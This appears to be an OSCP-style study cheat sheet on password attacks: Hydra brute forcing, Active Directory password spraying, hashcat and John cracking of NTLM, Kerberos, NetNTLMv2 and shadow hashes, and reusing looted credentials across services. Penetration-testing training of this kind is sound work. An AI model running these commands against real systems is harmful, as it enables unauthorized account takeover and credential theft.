# Password attacks & cracking

[← Back to index](../README.md)

> Enumerate usernames first (SMTP/SNMP/LDAP/web). Spray *looted* creds everywhere before brute-forcing — password reuse across SSH/SMB/WinRM/web/DB is the single most common OSCP win.

## Online brute force (Hydra)

```bash
# SSH
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP
# FTP
hydra -L users.txt -P pass.txt ftp://$IP
# HTTP POST form (adjust the failure string after the final ':')
hydra -l admin -P rockyou.txt $IP http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid"
# HTTP basic auth
hydra -L users.txt -P pass.txt $IP http-get /admin
# RDP / SMB (go gentle — lockouts!)
hydra -l $USER -P pass.txt rdp://$IP
netexec smb $IP -u users.txt -p pass.txt           # spray (watch lockout policy)
```
> **Lockout risk:** on AD/SMB/RDP, spray **one** password across many users, not many passwords on one user. Check the lockout policy first (`netexec smb $IP -u $USER -p $PASS --pass-pol`).

## Password spraying (AD)

```bash
netexec smb $DC -u users.txt -p 'Season2026!' --continue-on-success
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Welcome1'
```

## Hash identification

```bash
hashid '$6$...'        ;  hash-identifier
# or recognise by shape: $1$=md5crypt, $6$=sha512crypt, 32hex=NTLM/MD5, krb5tgs$23$=Kerberoast, krb5asrep=AS-REP
```

## Cracking (Hashcat)

```bash
# NTLM (from SAM/secretsdump)
hashcat -m 1000 hashes.txt rockyou.txt
# Kerberoast TGS-REP
hashcat -m 13100 tgs.txt rockyou.txt
# AS-REP roast
hashcat -m 18200 asrep.txt rockyou.txt
# NetNTLMv2 (Responder captures)
hashcat -m 5600 netntlm.txt rockyou.txt
# Linux sha512crypt (/etc/shadow)
hashcat -m 1800 shadow.txt rockyou.txt
# with rules
hashcat -m 1000 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

## Cracking (John)

```bash
unshadow /etc/passwd /etc/shadow > unshadowed.txt
john --wordlist=rockyou.txt unshadowed.txt
john --show unshadowed.txt
# format helpers in /usr/share/john/*2john:
ssh2john id_rsa > id.hash ; john --wordlist=rockyou.txt id.hash     # passphrase on a private key
zip2john secret.zip > zip.hash ; keepass2john db.kdbx > kp.hash
```

## Making targeted wordlists

```bash
cewl http://$IP -m 5 -w cewl.txt            # scrape the site for words
# mutate with hashcat rules, or add season/year + ! suffixes manually
```

## Reusing what you find

```mermaid
flowchart LR
  A["Creds found (config/DB/crack)"] --> B["SSH"]
  A --> C["SMB / WinRM"]
  A --> D["Web / admin panels"]
  A --> E["RDP / MSSQL"]
  A --> F["Spray across AD users"]
```
Every credential is a master key to try **everywhere** — this is where most footholds and pivots actually come from.
